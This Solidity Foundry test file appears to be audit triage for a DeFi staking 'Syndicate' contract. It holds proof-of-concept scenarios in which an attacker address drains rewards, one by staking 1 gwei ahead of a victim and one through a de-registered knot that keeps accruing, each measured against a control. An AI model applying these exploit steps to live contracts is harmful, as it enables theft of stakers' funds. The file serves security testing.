// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;
import "./Defaults.sol";

/// Triage probes for Syndicate items (S02, S03, S09/D01). Not promotion evidence: S09/S02 need owner calls.
contract SyndicateTriageTest is Defaults {
    SyndicateMock syn;
    MockERC20 seth;

    function _keys(bytes memory k) internal pure returns (bytes[] memory a) { a = new bytes[](1); a[0] = k; }
    function _amts(uint256 v) internal pure returns (uint256[] memory a) { a = new uint256[](1); a[0] = v; }

    function _setup() internal {
        (syn, seth) = _deployDefaults();
    }

    // S09 / D01: knot de-registered while accumulatedETHPerFreeFloatingShare == 0 keeps earning from global index.
    function _s09(bool deregister) internal returns (uint256 shortfall) {
        _setup();
        address attacker = makeAddr("attacker");
        address bob = makeAddr("bob");
        vm.startPrank(accountOne);
        seth.transfer(attacker, 12 ether);
        seth.transfer(bob, 12 ether);
        vm.stopPrank();
        vm.prank(admin);
        syn.registerKnotsToSyndicate(_keys(blsPubKeyTwo));
        vm.startPrank(attacker); seth.approve(address(syn), 12 ether); syn.stake(_keys(blsPubKeyOne), _amts(12 ether), attacker); vm.stopPrank();
        vm.startPrank(bob); seth.approve(address(syn), 12 ether); syn.stake(_keys(blsPubKeyTwo), _amts(12 ether), bob); vm.stopPrank();
        if (deregister) { vm.prank(admin); syn.deRegisterKnots(_keys(blsPubKeyOne)); }
        vm.deal(address(this), 10 ether);
        (bool ok,) = address(syn).call{value: 10 ether}(""); require(ok);
        vm.prank(attacker); syn.claimAsStaker(attacker, _keys(blsPubKeyOne));
        vm.prank(bob); syn.claimAsStaker(bob, _keys(blsPubKeyTwo));
        // remaining collateralized owners' entitlement vs balance
        uint256 owed = syn.previewUnclaimedETHAsCollateralizedSlotOwner(accountFour, blsPubKeyTwo);
        if (!deregister) owed += syn.previewUnclaimedETHAsCollateralizedSlotOwner(accountTwo, blsPubKeyOne);
        uint256 bal = address(syn).balance;
        emit log_named_uint("attackerETH", attacker.balance);
        emit log_named_uint("bobETH", bob.balance);
        emit log_named_uint("owedToSlotOwners", owed);
        emit log_named_uint("syndicateBalance", bal);
        shortfall = owed > bal ? owed - bal : 0;
    }

    function test_S09_deregZeroSnapshot() public { emit log_named_uint("HARM", _s09(true)); }
    function test_S09_control() public { emit log_named_uint("HARM", _s09(false)); }

    // S03: 1-gwei front-runner captures the whole free-floating backlog accrued while totalFreeFloatingShares == 0.
    function _s03(bool frontrun) internal returns (uint256 victimGot, uint256 attackerGot) {
        _setup();
        address attacker = makeAddr("attacker");
        address victim = makeAddr("victim");
        vm.startPrank(accountOne);
        seth.transfer(attacker, 1 gwei);
        seth.transfer(victim, 12 ether);
        vm.stopPrank();
        vm.deal(address(this), 4 ether);
        (bool ok,) = address(syn).call{value: 4 ether}(""); require(ok);
        if (frontrun) { vm.startPrank(attacker); seth.approve(address(syn), 1 gwei); syn.stake(_keys(blsPubKeyOne), _amts(1 gwei), attacker); vm.stopPrank(); }
        vm.startPrank(victim); seth.approve(address(syn), 12 ether - 1 gwei); syn.stake(_keys(blsPubKeyOne), _amts(12 ether - 1 gwei), victim); vm.stopPrank();
        vm.prank(victim); syn.claimAsStaker(victim, _keys(blsPubKeyOne));
        if (frontrun) { vm.prank(attacker); syn.claimAsStaker(attacker, _keys(blsPubKeyOne)); }
        victimGot = victim.balance; attackerGot = attacker.balance;
        emit log_named_uint("victimETH", victimGot);
        emit log_named_uint("attackerETH", attackerGot);
    }
    function test_S03_frontrun() public { _s03(true); }
    function test_S03_control() public { _s03(false); }

    // S02: ETH received while zero knots are registered; is it lost or later distributed?
    function test_S02_zeroKnots() public {
        _setup();
        vm.prank(admin); syn.deRegisterKnots(_keys(blsPubKeyOne));
        vm.deal(address(this), 2 ether);
        (bool ok,) = address(syn).call{value: 2 ether}(""); require(ok);
        vm.prank(admin); syn.registerKnotsToSyndicate(_keys(blsPubKeyTwo));
        vm.prank(accountFour); syn.claimAsCollateralizedSLOTOwner(accountFour, _keys(blsPubKeyTwo));
        emit log_named_uint("knotTwoSlotOwnerGot", accountFour.balance);
        emit log_named_uint("leftInSyndicate", address(syn).balance);
        emit log_named_uint("unprocessedFreeFloating", syn.getUnprocessedETHForAllFreeFloatingSlot());
    }
}
